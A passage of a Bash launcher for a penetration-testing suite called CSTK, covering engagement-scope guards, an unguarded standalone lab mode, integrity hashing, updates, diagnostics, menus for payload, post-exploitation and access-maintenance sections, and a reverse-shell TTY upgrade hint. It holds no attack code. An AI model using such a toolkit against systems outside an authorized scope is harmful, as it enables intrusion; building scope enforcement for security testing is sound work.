    # Status is rendered by clear()/the menu. A background runuser writer can
    # race hidden password prompts and leave delayed session teardown output.
    stop_engagement_hud
}

show_engagement_status() {
    if [[ -n "${CSTK_ENGAGEMENT_SLUG:-}" ]]; then
        run_engagement_helper status "$CSTK_ENGAGEMENT_SLUG"
    elif [[ "${CSTK_STANDALONE_LAB:-}" == 1 ]]; then
        echo "STANDALONE LAB | NO ENGAGEMENT SCOPE ENFORCEMENT"
    else
        echo "ENGAGEMENT: none selected | G: engagement | L: standalone lab (unguarded)"
    fi
}

# Use the entire terminal for each page; never reserve scrolling rows over prompts.
clear() {
    local rows
    rows="$(tput lines 2>/dev/null || echo 24)"
    tput csr 0 "$((rows - 1))" 2>/dev/null || true
    command clear 2>/dev/null || true
    if [[ -n "${CSTK_ENGAGEMENT_ID:-}" ]]; then
        show_engagement_status | head -n 2
    fi
}

select_standalone_lab() {
    local answer
    [[ -z "${CSTK_ENGAGEMENT_ID:-}" ]] || { echo "Exit this session before entering standalone lab mode."; return 1; }
    echo "Standalone lab mode has NO engagement scope enforcement. Do not use it for client engagements."
    read -r -p "Type LAB to enable legacy tools for this session: " answer
    [[ "$answer" == LAB ]] || return 1
    export CSTK_STANDALONE_LAB=1
}

engagement_dispatch_guard() {
    local tool="$1"
    if [[ -z "${CSTK_ENGAGEMENT_ID:-}" && "${CSTK_STANDALONE_LAB:-}" == 1 ]]; then
        return 0
    fi
    case "$tool" in
        cstk_ai_analyst|google_dorks|username_gen|users_and_shells|extract_arch|r_b_g_wrapper|gpg_lookalike_wrapper|hash_id|create_exe_binary|post_x_2_go|array_enc_script)
            if [[ -n "${CSTK_ENGAGEMENT_SLUG:-}" ]]; then
                show_engagement_status || return 1
            fi
            return 0 ;;
    esac
    if [[ -n "${CSTK_ENGAGEMENT_ID:-}" ]]; then
        echo "STOP: $tool cannot enforce the selected engagement scope." >&2
    else
        echo "STOP: $tool is restricted in local mode. Starting an engagement will not unlock it." >&2
    fi
    return 1
}

run_guarded_operation() {
    local adapter="$1" target ports confirm
    stop_engagement_hud
    [[ -n "${CSTK_ENGAGEMENT_SLUG:-}" ]] || { echo "Select an active engagement with G first."; return 1; }
    clear
    show_engagement_status >/dev/null || return 1
    read -r -p "Target (TCP: explicit IP/CIDR; web: full HTTP(S) URL): " target
    ports="443"
    if [[ "$adapter" == tcp ]]; then
        read -r -p "TCP ports, comma separated: " ports
    fi
    read -r -p "Authorize this one bounded operation within the recorded rules? Type RUN: " confirm
    [[ "$confirm" == RUN ]] || return 1
    stop_engagement_hud
    tput csr 0 "$(( $(tput lines 2>/dev/null || echo 24) - 1 ))" 2>/dev/null || true
    run_engagement_helper run "$CSTK_ENGAGEMENT_SLUG" --adapter "$adapter" --target "$target" --ports "$ports" --confirm
    local rc=$?
    # Keep errors and run-record paths visible until the menu pause is read.
    start_engagement_hud
    return "$rc"
}


verify_integrity_refresh_key() {
    local supplied_hash

    supplied_hash="$(printf '%s' "$1" | sha256sum)" || return 1
    supplied_hash="${supplied_hash%% *}"
    [[ "$supplied_hash" == "$integrity_refresh_key_sha256" ]]
}

dec_file() {
    local encfile norm temp_output key_owner key_mode
    encfile="$1"
    norm="$2"

    if [[ -L "$lib_decryption_key" || ! -f "$lib_decryption_key" || ! -r "$lib_decryption_key" ]]; then
        echo -e "${R}[ ❌ ] CSTK's root-only library decryption key is unavailable.${X}"
        echo -e "${Y}Run install.sh as the CSTK owner to provision the key.${X}"
        return 1
    fi

    key_owner="$(stat -c '%U:%G' "$lib_decryption_key")" || return 1
    key_mode="$(stat -c '%a' "$lib_decryption_key")" || return 1
    if [[ "$key_owner" != "root:root" || "$key_mode" != "600" ]]; then
        echo -e "${R}[ ❌ ] CSTK refused an insecure library decryption key file.${X}"
        return 1
    fi

    temp_output="$(mktemp "${norm}.XXXXXX")" || {
        echo -e "${R}[ ❌ ] Unable to create a private decryption output file.${X}"
        return 1
    }

    if ! openssl enc -d -aes-256-cbc -salt -pbkdf2 \
        -in "$encfile" \
        -out "$temp_output" \
        -pass file:"$lib_decryption_key"; then
        rm -f -- "$temp_output"
        echo -e "${R}[ ❌ ] Unable to decrypt the requested CSTK library file.${X}"
        return 1
    fi

    chmod 700 "$temp_output"
    mv -f -- "$temp_output" "$norm"
}

wait_and_return() {
    [[ -t 0 && -t 1 ]] || return 0
    secure_user_data_permissions >/dev/null 2>&1 || true
    echo -e "${B} \nEnter key for main menu ${R} \nX to exit.\n ${X} "
    read -r -n 1 -p "${AA}" op || return 0
    if [[ "$op" =~ [Xx] ]]; then
        exit
    fi
    main_menu
}

show_tty_upgrade_guide() {
    local guide
    guide="$lib/tty_spawn_shell.md"

    if [[ ! -r "$guide" ]]; then
        echo -e "${R}[ ❌ ] TTY upgrade guide not found: $guide${X}" >&2
        return 1
    fi

    if [[ -t 0 && -t 1 ]]; then
        if command -v glow >/dev/null 2>&1; then
            glow -p "$guide"
        elif command -v less >/dev/null 2>&1; then
            less -R "$guide"
        else
            cat "$guide"
        fi
    else
        cat "$guide"
    fi
}

show_tty_upgrade_hint() {
    echo -e "${Y}\nIf the connection opens a basic shell, use the TTY upgrade guide:${X}"
    echo -e "${G}sudo cstk --tty${X}"
}

sync_installed_interfaces() {
    if ! bash "$lib/cstk_update.sh" sync-runtime "$home_dir"; then
        echo -e "${R}[ ❌ ] Unable to refresh the installed CSTK runtime files.${X}" >&2
        return 1
    fi
}

refresh_integrity_after_update() {
    local supplied_key

    if [[ ! -t 0 ]]; then
        echo -e "${R}[ ❌ ] An interactive terminal is required to authorize the integrity refresh.${X}" >&2
        return 1
    fi

    read -r -s -p "CSTK integrity refresh key: " supplied_key || return 1
    echo
    if ! verify_integrity_refresh_key "$supplied_key"; then
        unset supplied_key
        echo -e "${R}[ ❌ ] Integrity refresh authorization failed.${X}" >&2
        return 1
    fi
    unset supplied_key

    sync_installed_interfaces || return 1
    refresh_hashes
}

run_update_manager() {
    local mode="${1:-check}"
    local updater="$lib/cstk_update.sh"
    local update_rc

    if [[ ! -r "$updater" ]]; then
        echo -e "${R}[ ❌ ] CSTK update manager not found: $updater${X}" >&2
        return 1
    fi

    bash "$updater" "$mode" "$home_dir"
    update_rc=$?

    if [[ "$update_rc" -eq 20 ]]; then
        echo -e "${Y}CSTK was updated. The protected checksum manifest must now be rebuilt.${X}"
        if ! refresh_integrity_after_update; then
            echo -e "${R}CSTK will exit without executing the newly updated launcher.${X}" >&2
            return 1
        fi
        echo -e "${Y}Restarting the verified CSTK launcher.${X}"
        exec bash "$home_dir/cstk.sh"
    fi
    return "$update_rc"
}

load_auto_update_status() {
    if command -v systemctl >/dev/null 2>&1 &&
       systemctl is-enabled --quiet "$auto_update_unit" 2>/dev/null; then
        AUTO_UPDATES_ENABLED="on"
    else
        AUTO_UPDATES_ENABLED="off"
    fi
}

set_auto_updates() {
    local requested="${1:-toggle}"
    local update_time="${2:-}" timer_temp

    if [[ "$EUID" -ne 0 ]]; then
        echo -e "${R}[ ❌ ] Run CSTK with sudo to change automatic updates.${X}" >&2
        return 1
    fi
    if ! command -v systemctl >/dev/null 2>&1 ||
       [[ ! -f /etc/systemd/system/cstk-auto-update.timer ]]; then
        echo -e "${R}[ ❌ ] The CSTK automatic-update timer is not installed. Rerun install.sh.${X}" >&2
        return 1
    fi
    load_auto_update_status
    [[ "$requested" == "toggle" ]] && {
        if [[ "$AUTO_UPDATES_ENABLED" == "on" ]]; then requested="off"; else requested="on"; fi
    }
    case "$requested" in
        on)
            if [[ -z "$update_time" && -t 0 ]]; then
                read -r -p "Daily update time in 24-hour HH:MM format [03:00]: " update_time
                update_time="${update_time:-03:00}"
            fi
            update_time="${update_time:-03:00}"
            if [[ ! "$update_time" =~ ^([01][0-9]|2[0-3]):[0-5][0-9]$ ]]; then
                echo "Enter a valid 24-hour time such as 03:00 or 21:30." >&2
                return 2
            fi
            timer_temp=$(mktemp) || return 1
            sed "s/OnCalendar=.*/OnCalendar=*-*-* ${update_time}:00/" \
                /etc/systemd/system/cstk-auto-update.timer >"$timer_temp" || { rm -f -- "$timer_temp"; return 1; }
            install -m 0644 "$timer_temp" /etc/systemd/system/cstk-auto-update.timer || { rm -f -- "$timer_temp"; return 1; }
            rm -f -- "$timer_temp"
            install -d -m 0700 /var/lib/cstk || return 1
            printf '%s\n' "$update_time" > /var/lib/cstk/auto-update-time || return 1
            chmod 0600 /var/lib/cstk/auto-update-time || return 1
            systemctl daemon-reload || return 1
            systemctl enable --now "$auto_update_unit" || return 1
            rm -rf -- /var/lib/cstk/auto-update-work
            rm -f -- /var/lib/cstk/update-status
            AUTO_UPDATES_ENABLED="on"
            echo -e "${G}[ ✅ ] Automatic daily updates ENABLED for ${update_time}.${X}"
            ;;
        off)
            systemctl disable --now "$auto_update_unit" || return 1
            rm -rf -- /var/lib/cstk/auto-update-work
            rm -f -- /var/lib/cstk/update-status /var/lib/cstk/auto-update-time
            AUTO_UPDATES_ENABLED="off"
            echo -e "${Y}[ ℹ️  ] Automatic updates DISABLED; no daily update log will be kept.${X}"
            ;;
        status)
            echo "Automatic updates: $AUTO_UPDATES_ENABLED"
            [[ -r /var/lib/cstk/auto-update-time ]] && echo "Daily update time: $(</var/lib/cstk/auto-update-time)"
            systemctl list-timers "$auto_update_unit" --no-pager 2>/dev/null || true
            ;;
        *)
            echo "Usage: cstk --auto-update {on [HH:MM]|off|status}" >&2
            return 2
            ;;
    esac
}

handle_pending_automatic_update() {
    [[ -e /var/lib/cstk/auto-update-pending-integrity ]] || return 0
    echo -e "${Y}An automatic CSTK update was installed. Integrity hashes must be refreshed before CSTK continues.${X}"
    refresh_integrity_after_update || return 1
    rm -f -- /var/lib/cstk/auto-update-pending-integrity
}

check_updates_on_startup() {
    local update_rc status_file=/var/lib/cstk/update-status
    if [[ -s "$status_file" ]]; then
        echo -e "${Y}[ ⚠ ] $(<"$status_file")${X}"
    fi
    [[ -x /usr/local/libexec/cstk-update-check ]] || return 0
    /usr/local/libexec/cstk-update-check startup-check "$home_dir"
    update_rc=$?
    case "$update_rc" in
        0) ;;
        10) echo -e "${Y}[ ℹ️  ] CSTK-managed updates are available. Run sudo cstk --update, or enable automatic updates.${X}" ;;
        *) echo -e "${Y}[ ⚠ ] CSTK could not complete the startup update check. No startup log was retained.${X}" ;;
    esac
}

more_help() {
    help_file="$bin/help_file"
    bash "$help_file"
}

show_man_page() {
    if ! command -v man >/dev/null 2>&1; then
        echo -e "${Y}The man command is not installed. Use H for CSTK help or run: cstk --help${X}"
        return 1
    fi
    man cstk
}

print_execution_summary() {
    local tool="$1" status="$2" duration="$3" result_path="${4:-Not created}"
    printf '%b\n' \
        "${O}=== CSTK Execution Summary ===${X}" \
        "Tool:      $tool" \
        "Status:    $status" \
        "Duration:  ${duration}s" \
        "Results:   $result_path"
}

run_doctor() {
    local passed=0 warned=0 failed=0 item manifest doctor_output
    local -a required=(bash curl git jq openssl sha256sum timeout)

    doctor_pass() { printf '%b\n' "${G}[PASS]${X} $*"; ((passed+=1)); }
    doctor_warn() { printf '%b\n' "${Y}[WARN]${X} $*"; ((warned+=1)); }
    doctor_fail() { printf '%b\n' "${R}[FAIL]${X} $*"; ((failed+=1)); }

    printf '%b\n' "${O}CSTK Doctor - read-only diagnostics${X}" \
        'No packages, configuration, permissions, or services will be changed.' ''

    [[ $EUID -eq 0 ]] && doctor_pass 'CSTK is running with required root privileges.' || doctor_fail 'Run CSTK with sudo.'
    [[ -x "$home_dir/cstk.sh" && ! -L "$home_dir/cstk.sh" ]] && doctor_pass "Launcher is present at $home_dir/cstk.sh." || doctor_fail 'The CSTK launcher is missing, non-executable, or a symbolic link.'
    if [[ -x /usr/local/bin/cstk ]] &&
       [[ "$(realpath -e /usr/local/bin/cstk 2>/dev/null || true)" == "$home_dir/cstk.sh" ]]; then
        doctor_pass 'Global launcher resolves to this trusted CSTK checkout.'
    else
        doctor_fail 'Global launcher /usr/local/bin/cstk is missing or points outside this CSTK checkout.'
    fi

    for item in "${required[@]}"; do
        command -v "$item" >/dev/null 2>&1 && doctor_pass "Required command available: $item" || doctor_fail "Required command missing: $item"
    done

    manifest="$security_checks/sha256.checksum"
    if [[ -f "$manifest" && ! -L "$manifest" ]]; then
        if sha256sum --quiet -c "$manifest" >/dev/null 2>&1; then
            doctor_pass 'Protected CSTK files match the installed integrity manifest.'
        else
            doctor_fail 'Integrity verification failed. Compare this checkout with the trusted GitHub main branch before refreshing hashes.'
        fi
    else
        doctor_fail "Integrity manifest is missing or unsafe: $manifest"
    fi

    if command -v dpkg >/dev/null 2>&1; then
        doctor_output="$(dpkg --audit 2>&1 || true)"
        [[ -z "$doctor_output" ]] && doctor_pass 'dpkg reports no unfinished package operations.' || doctor_warn 'dpkg reports unfinished package work; review: sudo dpkg --audit'
    fi

    if command -v docker >/dev/null 2>&1; then
        timeout --foreground 30s docker info >/dev/null 2>&1 && doctor_pass 'Docker daemon is available.' || doctor_warn 'Docker is installed but unavailable or did not respond within 30 seconds.'
    else
        doctor_warn 'Docker is not installed; Web Check and Trivy project audit are unavailable.'
    fi

    if [[ -d "$CSTK_USER_DATA_DIR" && ! -L "$CSTK_USER_DATA_DIR" ]]; then
        run_as_cstk_user test -w "$CSTK_USER_DATA_DIR" && doctor_pass 'Private CSTK data directory is writable by the operator.' || doctor_fail 'Private CSTK data directory is not writable by the operator.'
    else
        doctor_warn 'Private CSTK data directory has not been created yet.'
    fi

    command -v man >/dev/null 2>&1 && man -w cstk >/dev/null 2>&1 && doctor_pass 'The cstk man page is installed.' || doctor_warn 'The cstk man page is unavailable; rerun install.sh to install it.'
    [[ -x /usr/local/libexec/cstk-update-check ]] && doctor_pass 'CSTK update helper is installed.' || doctor_warn 'CSTK update helper is unavailable.'
    if command -v systemctl >/dev/null 2>&1; then
        systemctl is-enabled --quiet cstk-auto-update.timer 2>/dev/null && doctor_pass 'Automatic-update timer is enabled.' || doctor_warn 'Automatic-update timer is disabled.'
    fi
    if [[ -d "$home_dir/.git" ]]; then
        [[ -z "$(git -C "$home_dir" status --porcelain 2>/dev/null)" ]] && doctor_pass 'Git checkout has no uncommitted changes.' || doctor_warn 'Git checkout contains uncommitted changes.'
    else
        doctor_warn 'This installation is not a Git checkout; archive updates still remain supported.'
    fi

    printf '\nDoctor summary: %d passed, %d warnings, %d failures.\n' "$passed" "$warned" "$failed"
    (( failed == 0 ))
}

show_guided_tour() {
    [[ -t 0 && -t 1 ]] || { echo 'The guided tour requires an interactive terminal.' >&2; return 2; }
    clear
    printf '%b\n' "${O}Welcome to CSTK${X}" \
        'CSTK groups tools into OSINT, payload, post-exploitation, ETC, and defensive workflows.' \
        'Use only systems you own or are explicitly authorized to assess.' ''
    read -r -p 'Press Enter for engagements and safety...' || return 0
    printf '%b\n' '' "${O}Engagements and lab mode${X}" \
        'Start in local mode. Local Lynis and project audits need no engagement or lab selection.' \
        'Choose G only when you want to manage an engagement or run guarded operations.' \
        'L explicitly enables standalone lab mode for legacy tools without scope enforcement.' ''
    read -r -p 'Press Enter for results and updates...' || return 0
    printf '%b\n' '' "${O}Results, help, and maintenance${X}" \
        "Private results are stored beneath $CSTK_USER_DATA_DIR." \
        'Use U for updates, A for automatic updates, M for the man page, H for help, and cstk --doctor for diagnostics.' \
        'Long and batch operations print or save summaries where supported.' ''
    read -r -p 'Press Enter to finish the tour...' || return 0
}

mark_tour_complete() {
    local marker="$CSTK_USER_DATA_DIR/.tour_complete"
    [[ ! -L "$marker" ]] || { echo 'Refusing an unsafe tour marker symbolic link.' >&2; return 1; }
    [[ ! -e "$marker" || -f "$marker" ]] || { echo 'Refusing a non-regular tour marker.' >&2; return 1; }
    run_as_cstk_user touch -- "$marker" && run_as_cstk_user chmod 600 -- "$marker"
}

maybe_show_first_run_tour() {
    local answer marker="$CSTK_USER_DATA_DIR/.tour_complete"
    [[ -f "$marker" && ! -L "$marker" ]] && return 0
    printf '%b\n' "${O}This appears to be your first CSTK launch.${X}"
    read -r -p 'Start the short guided tour? [Y/n]: ' answer || return 0
    if [[ ! "$answer" =~ ^[Nn]$ ]]; then
        show_guided_tour
    fi
    mark_tour_complete || echo -e "${Y}[WARN] Could not save the tour preference; it may be offered again.${X}"
}

delete_me_now() {
    local -a program_files program_directories

    trap '' SIGINT SIGQUIT SIGILL SIGTERM SIGCONT SIGABRT SIGCHLD SIGHUP SIGTSTP SIGTTIN SIGTOU 2>/dev/null

    program_files=(
        "/usr/local/bin/cstk"
        "$cstk_wrapper"
        "/usr/share/man/man1/cstk.1"
        "/usr/share/man/man1/cstk.1.gz"
        "$home_dir/cstk.sh"
        "$home_dir/install.sh"
        "$home_dir/uninstall.sh"
    )
    program_directories=(
        "/etc/cstk"
        "$home_dir/scripts/bin"
        "$home_dir/scripts/lib"
        "$security_checks"
    )

    rm -f -- "${program_files[@]}"
    rm -rf -- "${program_directories[@]}"
    command -v mandb >/dev/null 2>&1 && mandb >/dev/null 2>&1

    echo -e "${G}CSTK launchers and core program files were deleted.${X}"
    echo -e "${Y}Private user data, legacy Bank files, logs, wordlists, and installed system packages were preserved.${X}"
    exit 0
}

handle_integrity_failure() {
    local reason choice confirmation
    reason="$1"

    echo -e "${R}[ ⚠  ] ${reason}${X}"
    echo -e "${R}[ ❌ ] For your computer's safety, CSTK will not run.${X}"

    if [[ ! -t 0 ]]; then
        echo -e "${R}[ ❌ ] No interactive terminal is available. Exiting without making changes.${X}"
        exit 99
    fi

    echo -e "${Y}1 - Quit without making changes${X}"
    echo -e "${R}2 - Permanently delete CSTK's launchers and core program files${X}"
    read -r -s -p "Choice: " choice || exit 99
    echo

    if verify_integrity_refresh_key "$choice"; then
        sync_installed_interfaces || exit 1
        refresh_hashes || exit 1
        return 0
    fi

    case "${choice,,}" in
        2 | d | delete)
            echo -e "${R}This permanently removes CSTK's launchers and core program files.${X}"
            echo -e "${Y}Private user data, legacy Bank files, logs, wordlists, and installed packages will be preserved.${X}"
            read -r -p "Type DELETE CSTK to confirm: " confirmation || exit 99
            if [[ "$confirmation" == "DELETE CSTK" ]]; then
                delete_me_now
            fi
            echo -e "${Y}Deletion cancelled. CSTK will now exit.${X}"
            exit 99
            ;;
        *)
            echo -e "${Y}CSTK will now exit without making changes.${X}"
            exit 99
            ;;
    esac
}

refresh_hashes() {
    local manifest temp_manifest
    local -a hash_targets

    manifest="$security_checks/sha256.checksum"
    mkdir -p "$security_checks"

    hash_targets=(
        "$home_dir/cstk.sh"
        "$home_dir/uninstall.sh"
        "$home_dir/scripts/bin"
        "$home_dir/scripts/lib"
    )

    if [[ -f "$cstk_wrapper" ]]; then
        hash_targets+=("$cstk_wrapper")
    fi

    temp_manifest="$(mktemp "$security_checks/.sha256.checksum.XXXXXX")" || {
        echo -e "${R}[ ❌ ] Unable to create a temporary checksum manifest.${X}"
        return 1
    }

    if ! (
        set -o pipefail
        find "${hash_targets[@]}" \
            -type f \
            -exec sha256sum {} \; |
            LC_ALL=C sort > "$temp_manifest"
    ); then
        rm -f -- "$temp_manifest"
        echo -e "${R}[ ❌ ] Unable to rebuild the checksum manifest.${X}"
        return 1
    fi

    chmod 600 "$temp_manifest"
    mv -f -- "$temp_manifest" "$manifest"

    if ! sha256sum -c --quiet "$manifest"; then
        echo -e "${R}[ ❌ ] The new checksum manifest did not pass validation.${X}"
        return 1
    fi

    echo -e "${G}[ ✅ ] CSTK integrity hashes refreshed successfully.${X}"
}

check_hash() {
    local manifest
    manifest="$security_checks/sha256.checksum"

    if [[ ! -s "$manifest" ]]; then
        handle_integrity_failure "CSTK checksum manifest is missing."
        return $?
    fi

    if ! sha256sum -c --quiet "$manifest"; then
        handle_integrity_failure "CSTK integrity verification failed."
        return $?
    fi
}

header() {
    local random=$((RANDOM % 8 + 1))
    # The sourced Fonts functions read these dynamically scoped color variables.
    # shellcheck disable=SC2034
    local r="$R" g="$G" y="$Y" b="$B" p="$P" c="$C" x="$X"

    case $random in
        1) braille_fonts ;;
        2) digital_fonts ;;
        3) emboss_fonts ;;
        4) future_fonts ;;
        5) letter_fonts ;;
        6) pagga_fonts ;;
        7) script_fonts ;;
        8) term_fonts ;;
        *) echo "" ;;
    esac
}

load_fonts_config() {
    if [[ -f "$fonts_config_file" ]]; then
        FONTS_ENABLED=$(<"$fonts_config_file")
    else
        FONTS_ENABLED="off"
    fi

    if [[ "$FONTS_ENABLED" != "on" && "$FONTS_ENABLED" != "off" ]]; then
        FONTS_ENABLED="off"
    fi

    if [[ ! -f "$fonts_config_file" ]] || [[ "$(<"$fonts_config_file")" != "$FONTS_ENABLED" ]]; then
        printf '%s\n' "$FONTS_ENABLED" >"$fonts_config_file"
    fi
}

show_header_if_enabled() {
    if [[ "$FONTS_ENABLED" != "on" || "${HEADER_SHOWN:-no}" == "yes" ]]; then
        return 0
    fi

    if ! declare -F braille_fonts >/dev/null; then
        echo -e "${R}[ ❌ ] Fonts library not found: $lib/Fonts${X}" >&2
        return 1
    fi

    HEADER_SHOWN="yes"
    clear
    header
}

toggle_fonts() {
    load_fonts_config

    if [[ "$FONTS_ENABLED" == "on" ]]; then
        FONTS_ENABLED="off"
        echo -e "\n[ 🔤 ] Animated headers have been DISABLED"
    elif ! declare -F braille_fonts >/dev/null; then
        echo -e "${R}\n[ ❌ ] Cannot enable animated headers; the Fonts library is missing.${X}"
        return 1
    else
        FONTS_ENABLED="on"
        HEADER_SHOWN="no"
        echo -e "\n[ 🔤 ] Animated headers have been ENABLED"
    fi

    printf '%s\n' "$FONTS_ENABLED" >"$fonts_config_file"
    sleep 1
}

function logo_error() {
    echo '

                                      ______
                                   .-"      "-.
                                  /            \
                      _          |              |          _
                     ( \         |,  .-.  .-.  ,|         / )
                      > "=._     | )(__/  \__)( |     _.=" <
                     (_/"=._"=._ |/     /\     \| _.="_.="\_)
                            "=._"(_     ^^     _)"_.="
                                "=\__|IIIIII|__/="
                               _.="| \IIIIII/ |"=._
                     _     _.="_.="\          /"=._"=._     _
                    ( \_.="_.="     `--------`     "=._"=._/ )
                     > _.="                            "=._ <
                    (_/                                    \_)
                              Cyber Security Tool Kit
'
}
# get users screen size for ascii art
columns="$(tput cols 2>/dev/null || printf '80')"

function logo_main() {
    echo -e "\n\n\n
                ${D} ################################
                ${D} #    ${G}   ____ ____ _____ _  __ ${D} #
                ${D} #    ${B}  / ___/ ___|_   _| |/ / ${D} #
                ${D} #    ${R} | |   \___ \ | | | ' /  ${D} #
                ${D} #    ${P} | |___ ___) || | | . \  ${D} #
                ${D} #    ${O}  \____|____/ |_| |_|\_\ ${D} #
                ${D} ################################  ${X}"
}

function logo_main2() {
echo -e "\n\n\n
\t${D} ##################################################################################################################################
\t${D} # ${G}	   ______      __                   _____                      _ __             ______            __     __ __ _ __    ${D}   #
\t${D} # ${B}	  / ____/_  __/ /_  ___  _____     / ___/___  _______  _______(_) /___  __     /_  __/___  ____  / /    / //_/(_) /_   ${D}   #
\t${D} # ${R}	 / /   / / / / __ \/ _ \/ ___/     \__ \/ _ \/ ___/ / / / ___/ / __/ / / /      / / / __ \/ __ \/ /    / ,<  / / __/   ${D}   #
\t${D} # ${P}	/ /___/ /_/ / /_/ /  __/ /        ___/ /  __/ /__/ /_/ / /  / / /_/ /_/ /      / / / /_/ / /_/ / /    / /| |/ / /_     ${D}   #
\t${D} # ${Y}	\____/\__, /_.___/\___/_/        /____/\___/\___/\__,_/_/  /_/\__/\__, /      /_/  \____/\____/_/    /_/ |_/_/\__/     ${D}   #
\t${D} # ${O}	     /____/                                                      /____/                                                ${D}   #
\t${D} ################################################################################################################################## ${X}"
}

function logo_recon() {
echo -e "\n\n\n ${g}
 _____
|  __ \
| |__) |___  ___ ___  _ __
|  _  // _ \/ __/ _ \| '_ \
| | \ \  __/ (_| (_) | | | |
|_|  \_\___|\___\___/|_| |_|
"
}

function logo_scanning() {
echo -e "\n\n\n ${g}
  _____                       _
 / ____|                     (_)
| (___   ___ __ _ _ __  _ __  _ _ __   __ _
 \___ \ / __/ _\` | '_ \| '_ \| | '_ \ / _\` |
 ____) | (_| (_| | | | | | | | | | | | (_| |
|_____/ \___\__,_|_| |_|_| |_|_|_| |_|\__, |
                                       __/ |
                                      |___/
"
}

function logo_vuln_ass() {
echo -e "\n\n\n ${g}
▌ ▌   ▜             ▌  ▗▜ ▗▐      ▞▀▖                         ▐
▚▗▘▌ ▌▐ ▛▀▖▞▀▖▙▀▖▝▀▖▛▀▖▄▐ ▄▜▀ ▌ ▌ ▙▄▌▞▀▘▞▀▘▞▀▖▞▀▘▞▀▘▛▚▀▖▞▀▖▛▀▖▜▀
▝▞ ▌ ▌▐ ▌ ▌▛▀ ▌  ▞▀▌▌ ▌▐▐ ▐▐ ▖▚▄▌ ▌ ▌▝▀▖▝▀▖▛▀ ▝▀▖▝▀▖▌▐ ▌▛▀ ▌ ▌▐ ▖
 ▘ ▝▀▘ ▘▘ ▘▝▀▘▘  ▝▀▘▀▀ ▀▘▘▀▘▀ ▗▄▘ ▘ ▘▀▀ ▀▀ ▝▀▘▀▀ ▀▀ ▘▝ ▘▝▀▘▘ ▘ ▀
"
}

function logo_exploitation() {
echo -e "\n\n\n ${g}
▛▀▘      ▜    ▗▐     ▐  ▗
▙▄ ▚▗▘▛▀▖▐ ▞▀▖▄▜▀ ▝▀▖▜▀ ▄ ▞▀▖▛▀▖
▌  ▗▚ ▙▄▘▐ ▌ ▌▐▐ ▖▞▀▌▐ ▖▐ ▌ ▌▌ ▌
▀▀▘▘ ▘▌   ▘▝▀ ▀▘▀ ▝▀▘ ▀ ▀▘▝▀ ▘ ▘
"
}

function logo_maintain_access() {
echo -e "\n\n\n ${g}
▙▗▌   ▗    ▐     ▗    ▗        ▞▀▖
▌▘▌▝▀▖▄ ▛▀▖▜▀ ▝▀▖▄ ▛▀▖▄ ▛▀▖▞▀▌ ▙▄▌▞▀▖▞▀▖▞▀▖▞▀▘▞▀▘
▌ ▌▞▀▌▐ ▌ ▌▐ ▖▞▀▌▐ ▌ ▌▐ ▌ ▌▚▄▌ ▌ ▌▌ ▖▌ ▖▛▀ ▝▀▖▝▀▖
▘ ▘▝▀▘▀▘▘ ▘ ▀ ▝▀▘▀▘▘ ▘▀▘▘ ▘▗▄▘ ▘ ▘▝▀ ▝▀ ▝▀▘▀▀ ▀▀
"
}

function logo_osint() {
echo -e "\n\n\n ${g}
\t\t	   ____     _____    ____   _   __   ______ ${X}
\t\t	  / __ \   / ___/   /  _/  / | / /  /_  __/ ${G}
\t\t	 / / / /   \__ \    / /   /  |/ /    / /    ${B}
\t\t	/ /_/ /   ___/ /  _/ /   / /|  /    / /     ${R}
\t\t	\____/   /____/  /___/  /_/ |_/    /_/      ${P}
\t\t                                                ${X}"
}

function logo_payload() {
echo -e "\n\n\n ${G}
\t\t	    ____  _____  ____    ____  ___    ____  _____ ${B}
\t\t	   / __ \/   \ \/ / /   / __ \/   |  / __ \/ ___/ ${R}
\t\t	  / /_/ / /| |\  / /   / / / / /| | / / / /\__ \  ${Y}
\t\t	 / ____/ ___ |/ / /___/ /_/ / ___ |/ /_/ /___/ /  ${P}
\t\t	/_/   /_/  |_/_/_____/\____/_/  |_/_____//____/   ${O}
\t\t                                                      ${X}"
}

function logo_postexploit() {
echo -e "\n\n\n ${P}
\t\t	    ____  ____  ___________   _______  __ ____  __    ____  __________ ${G}
\t\t	   / __ \/ __ \/ ___/_  __/  / ____/ |/ // __ \/ /   / __ \/  _/_  __/ ${B}
\t\t	  / /_/ / / / /\__ \ / /    / __/  |   // /_/ / /   / / / // /  / /    ${O}
\t\t	 / ____/ /_/ /___/ // /    / /___ /   |/ ____/ /___/ /_/ // /  / /     ${Y}
\t\t	/_/    \____//____//_/    /_____//_/|_/_/   /_____/\____/___/ /_/      ${X}"
}

function logo_etc() {
echo -e "\n\n\n ${G}
\t\t	    ______   ______   ______ ${B}
\t\t	   / ____/  /_  __/  / ____/ ${O}
\t\t	  / __/      / /    / /      ${P}
\t\t	 / /___     / /    / /___    ${Y}
\t\t	/_____/    /_/     \____/    ${X}"
}

function logo_help() {
echo -e "\n\n\n ${B}
\t\t 	    _/    _/${G}  _/_/_/_/${O}  _/      ${R}  _/_/_/  ${B}
\t\t	   _/    _/${G}  _/      ${O}  _/      ${R}  _/    _/${B}
\t\t	  _/_/_/_/${G}  _/_/_/  ${O}  _/      ${R}  _/_/_/  ${B}
\t\t	 _/    _/${G}  _/      ${O}  _/      ${R}  _/      ${B}
\t\t	_/    _/${G}  _/_/_/_/${O}  _/_/_/_/${R}  _/      ${X}"
}

check_if_password_is_needed() {
    if [[ -f "$config_file" ]]; then
        AUTH_ENABLED=$(<"$config_file")
    else
        AUTH_ENABLED="on"
        printf '%s\n' "$AUTH_ENABLED" >"$config_file"
    fi
    if [[ ! -f "$hash_file" ]]; then
        : >"$hash_file"
        chmod 600 "$hash_file"
    fi
    if [[ "$AUTH_ENABLED" == "on" ]]; then
        getpasswd
    else
        maybe_show_first_run_tour
        main_menu
    fi
}

toggle_auth() {
    [[ -f "$hash_file" ]] || touch "$hash_file" && chmod 600 "$hash_file"
    if [[ -f "$config_file" ]]; then
        AUTH_ENABLED=$(<"$config_file")
    else
        AUTH_ENABLED="on" # default to secure mode
        echo "$AUTH_ENABLED" > "$config_file"
    fi

    if [[ "$AUTH_ENABLED" == "on" ]]; then
        AUTH_ENABLED="off"
        echo -e "\n[ 🔓 ] Authentication has been DISABLED"
    else
        AUTH_ENABLED="on"
        echo -e "\n[ 🔒 ] Authentication has been ENABLED"
    fi
    printf '%s\n' "$AUTH_ENABLED" > "$config_file"
    sleep 1
}

create_password() {
    local hashed_password name password password2
    if [[ -z "$1" ]]; then
        echo -e "\n[ 🔐 ] Enter a username:"
        read -r name
    else
        name="$1"
    fi
    if grep -q "^${name}[[:space:]]" "$hash_file"; then
